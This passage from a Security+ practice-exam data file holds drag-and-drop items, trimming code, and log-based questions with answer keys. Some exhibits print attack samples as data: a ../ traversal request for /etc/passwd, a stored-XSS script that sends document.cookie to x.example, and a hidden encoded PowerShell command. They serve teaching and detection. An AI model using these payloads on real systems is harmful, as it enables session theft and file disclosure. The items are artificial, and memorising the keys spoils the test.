engineers","icon":"grid","correct":"role"},{"id":"w7","label":"Invoice-fraud and payment-verification briefing for the finance team","icon":"file","correct":"role"},{"id":"w8","label":"Executive briefing on whaling and regulatory exposure","icon":"shield","correct":"role"},{"id":"w9","label":"Physical-security walkthrough for reception and facilities staff","icon":"home","correct":"role"}],"zones":[{"id":"initial","label":"Initial training","desc":"Before access or on joining"},{"id":"recurring","label":"Recurring awareness","desc":"Scheduled refreshers for everyone"},{"id":"corrective","label":"Corrective training","desc":"After a failure or incident"},{"id":"role","label":"Role-based training","desc":"Tailored to a function or risk"}],"explanation":"Initial training precedes access, recurring awareness keeps the whole workforce current, corrective training follows a failure or incident, and role-based training addresses the specific risks of a function such as engineering, finance, executives or facilities.","reference":"Objective 5.6 - Security awareness"},{"id":"pbq060","type":"pbq-sequence","domain":"5.0","obj":"5.3","title":"Vendor Onboarding Ordering","scenario":"A company is onboarding a new payroll provider that will process employee data. Order the due-diligence and onboarding activities from FIRST to LAST. One action is not part of a controlled onboarding - place it in the Invalid Step zone.","items":[{"id":"v0","label":"Define the business need and classify the data the vendor will process","correctPosition":0},{"id":"v1","label":"Tier the vendor by criticality and inherent risk","correctPosition":1},{"id":"v2","label":"Send a due-diligence questionnaire and review the vendor's independent reports","correctPosition":2},{"id":"v3","label":"Complete legal and security review of the contract terms and data-processing obligations","correctPosition":3},{"id":"v4","label":"Sign the agreement with security requirements, notification duties and a right to audit","correctPosition":4},{"id":"v5","label":"Integrate with least-privilege access, scoped credentials and monitoring","correctPosition":5},{"id":"v6","label":"Add the vendor to the continuous monitoring and periodic review schedule","correctPosition":6},{"id":"v7","label":"At exit, confirm data return and certified destruction","correctPosition":7},{"id":"ch-invalid","label":"Grant production access on day one and complete due diligence only if an incident occurs","correctPosition":-1,"invalid":true}],"explanation":"Onboarding runs need, tiering, due diligence, contract review, signature, least-privilege integration, ongoing monitoring and finally offboarding. Granting access before due diligence inverts the control order and leaves the organisation exposed to an unassessed vendor.","reference":"Objective 5.3 - Third-party risk"},{"id":"pbq061","type":"pbq-compliance","domain":"5.0","obj":"5.6","title":"Awareness Scenario Matching","scenario":"A training catalogue is being mapped to real incidents from the last quarter. Match each incident to the awareness topic that most directly addresses it.","pairs":[{"id":"i1","scenario":"An employee enters credentials on a look-alike login page delivered by email.","correct":"Phishing recognition and reporting"},{"id":"i2","scenario":"A caller convinces an analyst to read out a one-time passcode.","correct":"Vishing and verification procedures"},{"id":"i3","scenario":"A visitor follows a contractor through a badge-controlled door.","correct":"Tailgating and visitor escorting"},{"id":"i4","scenario":"A contractor connects a found USB drive to a workstation.","correct":"Removable media handling"},{"id":"i5","scenario":"An employee approves an unexpected MFA push at 2 a.m.","correct":"MFA fatigue and push-bombing"},{"id":"i6","scenario":"A manager emails a customer list to a personal account to work from home.","correct":"Data handling and acceptable use"},{"id":"i7","scenario":"A developer commits an API key to a public repository.","correct":"Secrets management for engineers"},{"id":"i8","scenario":"A user does not report a suspicious email because they fear blame.","correct":"Reporting culture and non-punitive process"}],"frameworks":["Phishing recognition and reporting","Vishing and verification procedures","Tailgating and visitor escorting","Removable media handling","MFA fatigue and push-bombing","Data handling and acceptable use","Secrets management for engineers","Reporting culture and non-punitive process"],"explanation":"Each incident maps to a behaviour the programme can teach: identifying phishing, verifying callers, challenging tailgaters, controlling removable media, refusing unsolicited MFA prompts, handling data appropriately, managing secrets, and reporting without fear. Matching training to observed incidents keeps the programme evidence-driven.","reference":"Objective 5.6 - Security awareness"}];
PBQ_SEEDS.push(...DOMAIN_EXPANSION_PBQ);

// ============================================================
// PBQ RIGHT-SIZING: real SY0-701 PBQs are short tasks (a handful of
// drag-drops, rules or selections). Cap every PBQ at PBQ_MAX_DECISIONS
// scored decisions, keeping variety across zones/frameworks, and keep
// the scenario's stated count in step with what is shown.
// ============================================================
const PBQ_MAX_DECISIONS=6;
// Items judged outside the SY0-701 objectives: kept in the PBQ Lab, never drawn into exams.
const PBQ_OUT_OF_SCOPE={
  pbq058:'Audit evidence methods (inspection, inquiry, observation, reperformance) are auditor methodology beyond objective 5.5.',
  pbq066:'Standard/normal/emergency change types come from ITIL; objective 1.3 lists change-management processes, not change types.',
  pbq040:'Community and edge deployment-model classification is not in the SY0-701 objectives (it was in SY0-601).'};
const _NUMW=['zero','one','two','three','four','five','six','seven','eight','nine','ten','eleven','twelve'];
function _spreadPick(arr,keyOf,n){
  // Round-robin across groups (zone / framework) in first-seen order so every group stays represented.
  const groups=new Map();
  arr.forEach(x=>{const k=keyOf(x);if(!groups.has(k))groups.set(k,[]);groups.get(k).push(x);});
  const keep=new Set();let added=true;
  while(keep.size<n&&added){added=false;for(const g of groups.values()){const x=g.find(y=>!keep.has(y));if(x&&keep.size<n){keep.add(x);added=true;}}}
  return arr.filter(x=>keep.has(x));
}
function _evenPick(arr,n){
  if(arr.length<=n)return arr.slice();
  const idx=new Set();for(let i=0;i<n;i++)idx.add(Math.round(i*(arr.length-1)/(n-1)));
  return arr.filter((_,i)=>idx.has(i));
}
function _fixCount(q,from,to){
  if(from===to||!q.scenario)return;
  // Only spelled-out counts ("twelve requirements"); digits may be part of IPs, ports or times.
  const re=new RegExp('(^|[^A-Za-z0-9.])('+_NUMW[from]+')(?=[^A-Za-z0-9.]|$)','i');
  q.scenario=q.scenario.replace(re,(m,pre)=>pre+(_NUMW[to]||String(to)));
}
function pbqDecisions(q){
  switch(q.type){
    case 'pbq-firewall': return q.rules.filter(r=>!r.locked).length;
    case 'pbq-log': return 4;
    case 'pbq-sequence': return q.items.filter(i=>!i.invalid).length+(q.items.some(i=>i.invalid)?1:0);
    case 'pbq-placement': return q.items.length;
    case 'pbq-compliance': return q.pairs.length;
    case 'pbq-vulnscan': return q.correctPriority.length+q.findings.filter(f=>!q.correctPriority.includes(f.id)).length;
    case 'pbq-crypto': return q.nodes.length;
    default: return (q.tasks||[]).length;
  }
}
function rightSizePBQ(q,max){
  max=max||PBQ_MAX_DECISIONS;
  if(pbqDecisions(q)<=max)return q;
  const before=pbqDecisions(q);
  switch(q.type){
    case 'pbq-firewall': {
      let open=0;
      q.rules=q.rules.map(r=>{ if(r.locked)return r; open++; return open>max?Object.assign({},r,{locked:true,action:r.correct}):r; });
      break;
    }
    case 'pbq-sequence': {
      const inv=q.items.filter(i=>i.invalid);
      const valid=q.items.filter(i=>!i.invalid).sort((a,b)=>(a.correctPosition??0)-(b.correctPosition??0));
      const keep=new Set(_evenPick(valid,max-(inv.length?1:0)));
      q.items=q.items.filter(i=>i.invalid||keep.has(i));
      q.items.filter(i=>!i.invalid).sort((a,b)=>(a.correctPosition??0)-(b.correctPosition??0)).forEach((it,k)=>{it.correctPosition=k;});
      break;
    }
    case 'pbq-placement': {
      // Keep every "does not belong" item (scenarios state how many there are); trim the rest evenly across zones.
      const na=q.items.filter(i=>i.correct==='na');
      const keep=new Set([...na,..._spreadPick(q.items.filter(i=>i.correct!=='na'),i=>i.correct,Math.max(3,max-na.length))]);
      q.items=q.items.filter(i=>keep.has(i));
      break;
    }
    case 'pbq-compliance': q.pairs=_spreadPick(q.pairs,p=>p.correct,max); break;
    case 'pbq-vulnscan': {
      const room=Math.max(0,max-q.correctPriority.length);
      const others=q.findings.filter(f=>!q.correctPriority.includes(f.id)).slice(0,room).map(f=>f.id);
      q.findings=q.findings.filter(f=>q.correctPriority.includes(f.id)||others.includes(f.id));
      break;
    }
    case 'pbq-crypto': q.nodes=q.nodes.slice(0,max); break;
    default: if(q.tasks)q.tasks=q.tasks.slice(0,max);
  }
  _fixCount(q,before,pbqDecisions(q));
  q._trimmedFrom=before;
  return q;
}
PBQ_SEEDS.forEach(q=>{ rightSizePBQ(q); if(PBQ_OUT_OF_SCOPE[q.id]) q.outOfScope=PBQ_OUT_OF_SCOPE[q.id]; });
// Pool used to assemble exams (full forms and domain exams); the Lab still shows everything.
const PBQ_EXAM_POOL=PBQ_SEEDS.filter(q=>!q.outOfScope);
const EXHIBIT_MCQ=[{"id":"ex001","type":"mcq-single","domain":"4.0","obj":"4.9","evidence":{"type":"log","title":"auth.log - bastion01","lines":[{"ts":"02:11:04","level":"warn","msg":"sshd: Failed password for invalid user admin from 203.0.113.50 port 51122"},{"ts":"02:11:06","level":"warn","msg":"sshd: Failed password for invalid user test from 203.0.113.50 port 51130"},{"ts":"02:11:09","level":"warn","msg":"sshd: Failed password for invalid user oracle from 203.0.113.50 port 51141"},{"ts":"02:11:12","level":"warn","msg":"sshd: Failed password for backup from 203.0.113.50 port 51150"},{"ts":"02:11:15","level":"info","msg":"sshd: Accepted password for backup from 203.0.113.50 port 51158"},{"ts":"02:11:16","level":"info","msg":"sshd: pam_unix(sshd:session): session opened for user backup"}]},"stem":"An analyst reviews the exhibit after an overnight alert. What should the analyst conclude?","options":[{"id":"A","text":"A remote host guessed credentials and logged in as the backup account","correct":true},{"id":"B","text":"An administrator mistyped the backup password several times","correct":false},{"id":"C","text":"The SSH service restarted and replayed old sessions","correct":false},{"id":"D","text":"A port scan probed the server but never authenticated","correct":false}],"explanation":"Repeated failures for several usernames from one external address followed by a successful password login is a successful credential-guessing attack. The backup account should be disabled and investigated. A port scan would not show authentication attempts, and an administrator would not try invalid usernames.","reference":"Objective 4.9 - Data sources: log data"},{"id":"ex002","type":"mcq-single","domain":"4.0","obj":"4.4","evidence":{"type":"table","title":"SIEM rule statistics - last 7 days","columns":["Rule","Alerts","Source host","Analyst outcome"],"rows":[["Port sweep detected","8,412","10.9.0.15 (authorised scanner)","False positive 99%"],["Port sweep detected","14","10.4.2.77 (workstation)","True positive 2"],["Impossible travel","37","Various","True positive 11"]]},"stem":"Analysts are ignoring the port sweep rule because of alert volume. What is the BEST next step?","options":[{"id":"A","text":"Disable the port sweep rule until the volume drops","correct":false},{"id":"B","text":"Tune the rule to exclude the authorised scanner while keeping it for other hosts","correct":true},{"id":"C","text":"Raise the SIEM retention period so alerts can be reviewed later","correct":false},{"id":"D","text":"Forward all port sweep alerts to the help desk queue","correct":false}],"explanation":"Alert tuning removes known-good activity (the authorised scanner) so the rule keeps detecting real sweeps such as the workstation. Disabling the rule loses the two true positives; retention and forwarding do not fix alert fatigue.","reference":"Objective 4.4 - Alerting and monitoring: alert tuning"},{"id":"ex003","type":"mcq-single","domain":"4.0","obj":"4.5","evidence":{"type":"text","title":"edge-fw01 access list (evaluated top to bottom)","lines":["10 permit tcp any host 203.0.113.20 eq 443","20 deny   tcp host 198.51.100.66 host 203.0.113.20 eq 443","30 permit tcp 10.20.0.0/16 host 203.0.113.20 eq 22","40 deny   ip any any"]},"stem":"Traffic from 198.51.100.66 is still reaching the web server on 443. Why?","options":[{"id":"A","text":"Rule 40 overrides every rule above it","correct":false},{"id":"B","text":"Rule 20 uses the wrong protocol for HTTPS","correct":false},{"id":"C","text":"Rule 10 matches first, so rule 20 is never evaluated","correct":true},{"id":"D","text":"Rule 30 permits the address through the management range","correct":false}],"explanation":"Firewalls process rules top-down and stop at the first match. The broad permit in rule 10 matches the attacker before the specific deny in rule 20. Move the deny above the permit. Rule 40 only catches what nothing above matched.","reference":"Objective 4.5 - Firewall rules and access lists"},{"id":"ex004","type":"mcq-single","domain":"4.0","obj":"4.5","evidence":{"type":"text","title":"Message headers (excerpt)","lines":["From: \"Payroll\" <payroll@corp-example.com>","Received: from mail.badhost.example (198.51.100.23)","Received-SPF: fail (corp-example.com does not designate 198.51.100.23 as permitted sender)","Authentication-Results: dkim=none; dmarc=fail (p=none) header.from=corp-example.com","X-Delivered-To: inbox"]},"stem":"The spoofed message failed SPF but still reached the inbox. Which change would MOST directly stop similar messages?","options":[{"id":"A","text":"Publish a DMARC policy of quarantine or reject for corp-example.com","correct":true},{"id":"B","text":"Add the sending IP address to the SPF record","correct":false},{"id":"C","text":"Disable DKIM signing for outbound mail","correct":false},{"id":"D","text":"Lower the TTL on the domain MX record","correct":false}],"explanation":"DMARC with p=none only reports failures; receivers still deliver the message. A quarantine or reject policy tells receivers to act on SPF/DKIM failures. Adding the attacker to SPF would authorise the spoofing, and DKIM signing or MX TTL changes do not affect this message.","reference":"Objective 4.5 - Email security: SPF, DKIM, DMARC"},{"id":"ex005","type":"mcq-single","domain":"4.0","obj":"4.6","evidence":{"type":"table","title":"Quarterly access review - j.morgan","columns":["Role","Granted","Reason on record","Still required?"],"rows":[["Finance-Analyst","2026-03","Transfer to Finance","Yes"],["HR-Records-Read","2024-06","Previous HR role","No"],["Payroll-Approver","2024-09","Cover for HR lead","No"]]},"stem":"What does the review exhibit reveal?","options":[{"id":"A","text":"A shared account used by two departments","correct":false},{"id":"B","text":"Permissions from earlier roles were never removed","correct":true},{"id":"C","text":"An account that should be disabled for inactivity","correct":false},{"id":"D","text":"Separation of duties enforced correctly","correct":false}],"explanation":"Access from previous roles accumulated after the transfer (privilege creep). The fix is to remove HR-Records-Read and Payroll-Approver and to tie role changes to deprovisioning. Holding finance and payroll approval rights together also weakens separation of duties.","reference":"Objective 4.6 - Identity and access management: permission assignments"},{"id":"ex006","type":"mcq-single","domain":"4.0","obj":"4.3","evidence":{"type":"table","title":"Vulnerability scan summary","columns":["ID","CVSS","Asset","Exposure","Exploit status"],"rows":[["V-1","9.8","HR file server","Internal only","No known exploit"],["V-2","8.1","Remote access gateway","Internet-facing","Exploited in the wild"],["V-3","7.5","Print server","Internal only","Proof of concept"],["V-4","5.3","Intranet wiki","Internal only","No known exploit"]]},"stem":"The team can patch one item tonight. Which should it be?","options":[{"id":"A","text":"V-1, because it has the highest CVSS score","correct":false},{"id":"B","text":"V-3, because a proof of concept is public","correct":false},{"id":"C","text":"V-4, because it is the easiest to patch","correct":false},{"id":"D","text":"V-2, because it is internet-facing and actively exploited","correct":true}],"explanation":"Prioritisation weighs exposure and exploitation, not CVSS alone. An internet-facing gateway with active exploitation is the most likely to be attacked tonight. V-1 scores higher but is internal with no known exploit.","reference":"Objective 4.3 - Vulnerability analysis: prioritisation"},{"id":"ex007","type":"mcq-single","domain":"4.0","obj":"4.8","evidence":{"type":"log","title":"Incident ticket INC-2291 - activity log","lines":[{"ts":"10:02","level":"crit","msg":"EDR: ransomware behaviour detected on FS-03"},{"ts":"10:09","level":"info","msg":"Analyst: restored FS-03 from last night's backup"},{"ts":"10:41","level":"crit","msg":"EDR: ransomware behaviour detected on FS-03 again"},{"ts":"10:44","level":"info","msg":"Analyst: removed FS-03 from the network"},{"ts":"11:30","level":"info","msg":"Analyst: reimaged FS-03 and restored from backup"}]},"stem":"Why did the infection return at 10:41?","options":[{"id":"A","text":"The backup was taken after the infection began","correct":false},{"id":"B","text":"Recovery was attempted before the host was contained","correct":true},{"id":"C","text":"The EDR agent generated a false positive","correct":false},{"id":"D","text":"Lessons learned were skipped before recovery","correct":false}],"explanation":"The analyst restored the server while it was still connected and the attacker's foothold remained, so the ransomware ran again. Containment (isolating the host) must come before eradication and recovery.","reference":"Objective 4.8 - Incident response process"},{"id":"ex008","type":"mcq-single","domain":"4.0","obj":"4.9","evidence":{"type":"table","title":"NetFlow summary - 01:00 to 04:00","columns":["Source","Destination","Port","Bytes","30-day average"],"rows":[["10.2.3.4 (finance-db)","203.0.113.140","443","18.2 GB","52 MB"],["10.2.3.9 (web-01)","10.2.3.4","5432","410 MB","390 MB"],["10.2.3.4 (finance-db)","10.0.0.53","53","2 MB","2 MB"]]},"stem":"Which conclusion BEST fits the NetFlow data?","options":[{"id":"A","text":"The web tier is overloading the database","correct":false},{"id":"B","text":"Normal database replication to a cloud replica","correct":false},{"id":"C","text":"Possible data exfiltration from the database server","correct":true},{"id":"D","text":"A DNS misconfiguration on the database server","correct":false}],"explanation":"The database suddenly sent 18 GB to an unfamiliar external address outside business hours, far above its baseline. Replication would use a known destination and normally be documented. The web-to-database and DNS flows are in line with their averages.","reference":"Objective 4.9 - Data sources: network data"},{"id":"ex009","type":"mcq-single","domain":"4.0","obj":"4.1","evidence":{"type":"text","title":"core-sw01 running configuration (excerpt)","lines":["snmp-server community public RO","snmp-server community private RW","snmp-server host 10.9.0.20 version 2c public","ip ssh version 2"]},"stem":"Which change MOST improves the security of this switch's management?","options":[{"id":"A","text":"Replace the default community strings with SNMPv3 users using authentication and encryption","correct":true},{"id":"B","text":"Change SSH to version 1 for compatibility with older tools","correct":false},{"id":"C","text":"Add a second SNMP trap host for redundancy","correct":false},{"id":"D","text":"Rename the read-write community to \"admin\"","correct":false}],"explanation":"public/private are well-known defaults, and the read-write string lets anyone who guesses it change the configuration. SNMPv3 adds authentication and encryption. Renaming one string is weaker, SSH v1 is insecure, and another trap host adds nothing.","reference":"Objective 4.1 - Hardening network devices"},{"id":"ex010","type":"mcq-single","domain":"4.0","obj":"4.1","evidence":{"type":"text","title":"/etc/ssh/sshd_config (excerpt)","lines":["Port 22","PermitRootLogin yes","PasswordAuthentication yes","MaxAuthTries 6"]},"stem":"This internet-facing server is being brute forced. Which change MOST reduces the risk?","options":[{"id":"A","text":"Move SSH from port 22 to port 2222","correct":false},{"id":"B","text":"Increase MaxAuthTries to 10 to reduce lockouts","correct":false},{"id":"C","text":"Disable root login and require key-based authentication","correct":true},{"id":"D","text":"Enable verbose logging for all SSH sessions","correct":false}],"explanation":"Removing password authentication and direct root login defeats password guessing entirely. A different port only reduces noise, more tries helps the attacker, and verbose logging detects rather than prevents.","reference":"Objective 4.1 - Hardening servers"},{"id":"ex011","type":"mcq-single","domain":"4.0","obj":"4.6","evidence":{"type":"table","title":"Domain password policy","columns":["Setting","Value"],"rows":[["Minimum length","12"],["Complexity","Enabled"],["Maximum age","90 days"],["Password history","24"],["Account lockout threshold","0 (never lock)"]]},"stem":"An attacker is guessing passwords against the VPN portal. Which setting MOST directly allows this?","options":[{"id":"A","text":"Maximum age of 90 days","correct":false},{"id":"B","text":"Account lockout threshold of 0","correct":true},{"id":"C","text":"Password history of 24","correct":false},{"id":"D","text":"Minimum length of 12","correct":false}],"explanation":"With no lockout threshold an attacker can make unlimited online guesses. Length, complexity and history strengthen passwords; maximum age limits how long a stolen password works. None stop unlimited attempts.","reference":"Objective 4.6 - Password concepts and account lockout"},{"id":"ex012","type":"mcq-single","domain":"4.0","obj":"4.7","evidence":{"type":"text","title":"SOAR playbook: phishing-report (v3)","lines":["1. Trigger: user clicks the \"Report phish\" button","2. Extract sender, subject and URLs from the message","3. Search all mailboxes for messages with the same subject","4. Delete every match from all mailboxes","5. Notify the SOC channel with a summary"]},"stem":"Which change BEST reduces the risk of this playbook harming the business?","options":[{"id":"A","text":"Run the playbook only once per day","correct":false},{"id":"B","text":"Remove the notification step to reduce noise","correct":false},{"id":"C","text":"Add an analyst approval or quarantine step before the deletion","correct":true},{"id":"D","text":"Search by sender only instead of subject","correct":false}],"explanation":"Deleting every message that shares a subject could remove legitimate mail with no human check. A guard rail (approval or quarantine instead of delete) keeps the speed of automation while limiting damage from a false positive.","reference":"Objective 4.7 - Automation and orchestration: guard rails"},{"id":"ex013","type":"mcq-single","domain":"4.0","obj":"4.8","evidence":{"type":"table","title":"Chain of custody - laptop LT-0447","columns":["Date/time","Released by","Received by","Purpose"],"rows":[["03-Mar 09:10","R. Shah (responder)","M. Lee (evidence locker)","Storage"],["03-Mar 14:00","M. Lee (evidence locker)","-","Imaging"],["03-Mar 16:30","-","M. Lee (evidence locker)","Returned"]]},"stem":"Opposing counsel will challenge this evidence. What is the weakness?","options":[{"id":"A","text":"Imaging should have been done before storage","correct":false},{"id":"B","text":"The laptop should have been powered on for imaging","correct":false},{"id":"C","text":"The responder should not have signed the form","correct":false},{"id":"D","text":"No one recorded who held the laptop between 14:00 and 16:30","correct":true}],"explanation":"Chain of custody must show who held the evidence at every moment. The 14:00 to 16:30 entries name no recipient or releaser, leaving a gap that weakens admissibility.","reference":"Objective 4.8 - Digital forensics: chain of custody"},{"id":"ex014","type":"mcq-single","domain":"4.0","obj":"4.2","evidence":{"type":"table","title":"Asset inventory extract","columns":["Asset","Owner","Last seen","OS support"],"rows":[["SRV-OLD-07","(none)","412 days ago","End of life 2022"],["SRV-WEB-02","Web team","Today","Supported"],["LT-0991","A. Ito","Yesterday","Supported"]]},"stem":"What is the correct handling for SRV-OLD-07?","options":[{"id":"A","text":"Assign an owner, confirm it is unused, then decommission and sanitize it","correct":true},{"id":"B","text":"Leave it in place because it is not being used","correct":false},{"id":"C","text":"Patch it with the last available updates and keep it running","correct":false},{"id":"D","text":"Delete the inventory record so reports stay clean","correct":false}],"explanation":"An unowned, unsupported, long-unused asset is risk with no benefit. Asset management assigns ownership, then decommissions it with sanitization and an updated record. Deleting the record hides the risk.","reference":"Objective 4.2 - Asset management: disposal"},{"id":"ex015","type":"mcq-single","domain":"2.0","obj":"2.4","evidence":{"type":"log","title":"Web server access log","lines":[{"ts":"14:20:11","level":"info","msg":"198.51.100.17 \"GET /download?file=report.pdf HTTP/1.1\" 200 88210"},{"ts":"14:20:19","level":"info","msg":"198.51.100.17 \"GET /download?file=../../../../etc/passwd HTTP/1.1\" 200 2314"},{"ts":"14:20:27","level":"info","msg":"198.51.100.17 \"GET /download?file=../../../../etc/shadow HTTP/1.1\" 403 0"}]},"stem":"Which attack does the exhibit show?","options":[{"id":"A","text":"Directory traversal","correct":true},{"id":"B","text":"SQL injection","correct":false},{"id":"C","text":"Cross-site request forgery","correct":false},{"id":"D","text":"Buffer overflow","correct":false}],"explanation":"The ../ sequences step out of the download folder to read system files, and /etc/passwd was returned (200). Validate and canonicalise file paths and restrict the application to its folder.","reference":"Objective 2.4 - Application attacks"},{"id":"ex016","type":"mcq-single","domain":"2.0","obj":"2.4","evidence":{"type":"log","title":"Web application log","lines":[{"ts":"09:01:44","level":"info","msg":"POST /comments user=guest42 body=\"<script>fetch('//x.example/c?'+document.cookie)</script>\" 201"},{"ts":"09:02:10","level":"info","msg":"GET /comments user=m.ortiz 200"},{"ts":"09:02:31","level":"info","msg":"GET /comments user=admin 200"},{"ts":"09:03:05","level":"warn","msg":"x.example received cookie value for session=admin..."}]},"stem":"Which vulnerability is being exploited?","options":[{"id":"A","text":"Reflected cross-site scripting","correct":false},{"id":"B","text":"Cross-site request forgery","correct":false},{"id":"C","text":"Stored cross-site scripting","correct":true},{"id":"D","text":"Session fixation","correct":false}],"explanation":"The script was saved with the comment and runs for every later viewer, including the administrator, sending their cookies out. That is stored XSS. Reflected XSS only fires for someone who clicks a crafted link. Output encoding and HttpOnly cookies are the fixes.","reference":"Objective 2.4 - Application attacks"},{"id":"ex017","type":"mcq-single","domain":"2.0","obj":"2.4","evidence":{"type":"log","title":"Identity provider sign-in log","lines":[{"ts":"03:00:02","level":"warn","msg":"logon failure user=a.adams src=198.51.100.90 reason=bad password"},{"ts":"03:00:09","level":"warn","msg":"logon failure user=b.bauer src=198.51.100.90 reason=bad password"},{"ts":"03:00:15","level":"warn","msg":"logon failure user=c.chen src=198.51.100.90 reason=bad password"},{"ts":"03:00:22","level":"info","msg":"... 311 more accounts, one attempt each, same source ..."},{"ts":"03:41:50","level":"info","msg":"logon success user=r.patel src=198.51.100.90"}]},"stem":"Which attack BEST matches the pattern?","options":[{"id":"A","text":"Brute force against one account","correct":false},{"id":"B","text":"Password spraying","correct":true},{"id":"C","text":"Credential stuffing with breached pairs","correct":false},{"id":"D","text":"Pass-the-hash","correct":false}],"explanation":"One attempt per account across hundreds of accounts from one source keeps under lockout thresholds, which is password spraying. Brute force targets one account repeatedly; credential stuffing replays known username/password pairs.","reference":"Objective 2.4 - Indicators: password attacks"},{"id":"ex018","type":"mcq-single","domain":"2.0","obj":"2.2","evidence":{"type":"text","title":"Email received by staff","lines":["From: \"IT Service Desk\" <servicedesk@corp-examp1e.com>","Subject: Mandatory password reset by 17:00 today","Body: Your account will be locked. Reset now: https://corp-examp1e.com/sso/reset"]},"stem":"Which technique is the attacker relying on?","options":[{"id":"A","text":"A look-alike domain impersonating the company with urgency","correct":true},{"id":"B","text":"A watering hole on a site the staff already visit","correct":false},{"id":"C","text":"Vishing by a caller posing as IT","correct":false},{"id":"D","text":"A supply chain compromise of the mail provider","correct":false}],"explanation":"The domain swaps the letter l for the digit 1 (typosquatting / brand impersonation) and adds a deadline to rush the reader. Check sender domains and report rather than click.","reference":"Objective 2.2 - Human vectors: phishing"},{"id":"ex019","type":"mcq-single","domain":"2.0","obj":"2.4","evidence":{"type":"text","title":"EDR process tree - WS-FIN-12","lines":["outlook.exe"," └─ winword.exe  \"Invoice_4471.docm\"","     └─ cmd.exe /c powershell -nop -w hidden -enc JABjAD0A...","         └─ powershell.exe -> connects 198.51.100.44:443"]},"stem":"What was the MOST likely initial vector?","options":[{"id":"A","text":"A malicious macro in an emailed document","correct":true},{"id":"B","text":"A drive-by download from a compromised website","correct":false},{"id":"C","text":"An exploited remote desktop service","correct":false},{"id":"D","text":"A malicious USB device","correct":false}],"explanation":"Outlook opened a macro-enabled Word document, which spawned a hidden, encoded PowerShell command that called out. Blocking macros from the internet and attachment sandboxing address this vector.","reference":"Objective 2.4 - Indicators: malicious code"},{"id":"ex020","type":"mcq-single","domain":"2.0","obj":"2.4","evidence":{"type":"text","title":"arp -a on a user workstation","lines":["Interface: 192.168.10.57","  192.168.10.1     a4-5e-60-11-22-33     dynamic","  192.168.10.23    a4-5e-60-11-22-33     dynamic","  192.168.10.40    3c-22-fb-9a-01-7e     dynamic"]},"stem":"What does the ARP table suggest?","options":[{"id":"A","text":"A DHCP starvation attack","correct":false},{"id":"B","text":"A duplicate DNS record","correct":false},{"id":"C","text":"MAC flooding of the switch","correct":false},{"id":"D","text":"ARP poisoning for an on-path attack","correct":true}],"explanation":"The default gateway (.1) and another host (.23) resolve to the same MAC address, which indicates the host at .23 is impersonating the gateway to intercept traffic. Dynamic ARP inspection mitigates it.","reference":"Objective 2.4 - Network attacks"},{"id":"ex021","type":"mcq-single","domain":"3.0","obj":"3.4","evidence":{"type":"table","title":"Backup schedule","columns":["Day","Time","Type"],"rows":[["Sunday","23:00","Full"],["Monday","23:00","Differential"],["Tuesday","23:00","Differential"],["Wednesday","23:00","Differential"],["Thursday","23:00","Differential"]]},"stem":"The server fails on Thursday at 15:00. Which backups are needed to restore it?","options":[{"id":"A","text":"Sunday full only","correct":false},{"id":"B","text":"Sunday full plus Wednesday differential","correct":true},{"id":"C","text":"Sunday full plus Monday, Tuesday and Wednesday differentials","correct":false},{"id":"D","text":"Wednesday differential only","correct":false}],"explanation":"A differential holds every change since the last full backup, so only the most recent differential (Wednesday) is needed with the full. Incremental backups would need every backup in the chain.","reference":"Objective 3.4 - Backups"},{"id":"ex022","type":"mcq-single","domain":"3.0","obj":"3.2","evidence":{"type":"table","title":"Network zones and inbound rules","columns":["Host","Zone","Inbound from internet"],"rows":[["web-01","Screened subnet","443/TCP"],["mail-relay","Screened subnet","25/TCP"],["db-01 (customer data)","Screened subnet","3306/TCP"],["hr-app","Internal","None"]]},"stem":"Which design flaw should be fixed FIRST?","options":[{"id":"A","text":"The mail relay accepts SMTP from the internet","correct":false},{"id":"B","text":"The HR application has no internet access","correct":false},{"id":"C","text":"The customer database sits in the screened subnet and accepts connections from the internet","correct":true},{"id":"D","text":"The web server accepts HTTPS from the internet","correct":false}],"explanation":"A database holding customer data should be internal and reachable only from the application tier, never directly from the internet. Public web and mail services are expected in the screened subnet.","reference":"Objective 3.2 - Secure infrastructure: zones and placement"},{"id":"ex023","type":"mcq-single","domain":"3.0","obj":"3.3","evidence":{"type":"table","title":"Data catalogue entry","columns":["Dataset","Label","Contents","Location"],"rows":[["customer_export_2026","Public","Names, emails, national ID numbers","Shared marketing drive"]]},"stem":"What should be done with this dataset?","options":[{"id":"A","text":"Keep the label because marketing owns the drive","correct":false},{"id":"B","text":"Encrypt the drive but keep the Public label","correct":false},{"id":"C","text":"Delete the national ID column and keep the rest public","correct":false},{"id":"D","text":"Reclassify it as confidential or restricted and move it to a controlled location","correct":true}],"explanation":"National ID numbers are sensitive regulated data; the Public label is wrong and drives the wrong handling. Reclassify, restrict access and store it where controls match the classification.","reference":"Objective 3.3 - Data classification"},{"id":"ex024","type":"mcq-single","domain":"3.0","obj":"3.1","evidence":{"type":"text","title":"storage.tf (infrastructure as code)","lines":["resource \"storage_bucket\" \"invoices\" {","  name = \"acme-invoices\"","  acl  = \"public-read\"","  versioning = true","}"]},"stem":"Invoices in this bucket are appearing in search engines. What is the BEST fix?","options":[{"id":"A","text":"Turn off versioning on the bucket","correct":false},{"id":"B","text":"Change the ACL to private in the template and redeploy","correct":true},{"id":"C","text":"Rename the bucket so the URL changes","correct":false},{"id":"D","text":"Fix the ACL by hand in the cloud console only","correct":false}],"explanation":"The template sets public-read, so every deployment recreates the exposure. Fixing it in the code keeps the configuration consistent; a console-only fix drifts back on the next deployment.","reference":"Objective 3.1 - Architecture models: infrastructure as code"},{"id":"ex025","type":"mcq-single","domain":"3.0","obj":"3.4","evidence":{"type":"table","title":"Business impact analysis summary","columns":["System","RTO","RPO"],"rows":[["Online payments","15 minutes","0 minutes"],["Intranet","3 days","24 hours"],["HR portal","24 hours","24 hours"],["Archive search","1 week","1 week"]]},"stem":"Which system justifies a hot site with continuous replication?","options":[{"id":"A","text":"Online payments","correct":true},{"id":"B","text":"Intranet","correct":false},{"id":"C","text":"HR portal","correct":false},{"id":"D","text":"Archive search","correct":false}],"explanation":"A 15-minute RTO and zero data loss need fully equipped, replicated infrastructure (a hot site). The others tolerate hours or days, which warm or cold sites can meet at lower cost.","reference":"Objective 3.4 - Resilience: site considerations"},{"id":"ex026","type":"mcq-single","domain":"5.0","obj":"5.2","evidence":{"type":"table","title":"Risk register entry","columns":["Asset","Asset value","Exposure factor","ARO"],"rows":[["Regional warehouse systems","$400,000","50%","0.1 (once in 10 years)"]]},"stem":"What is the annualised loss expectancy for this 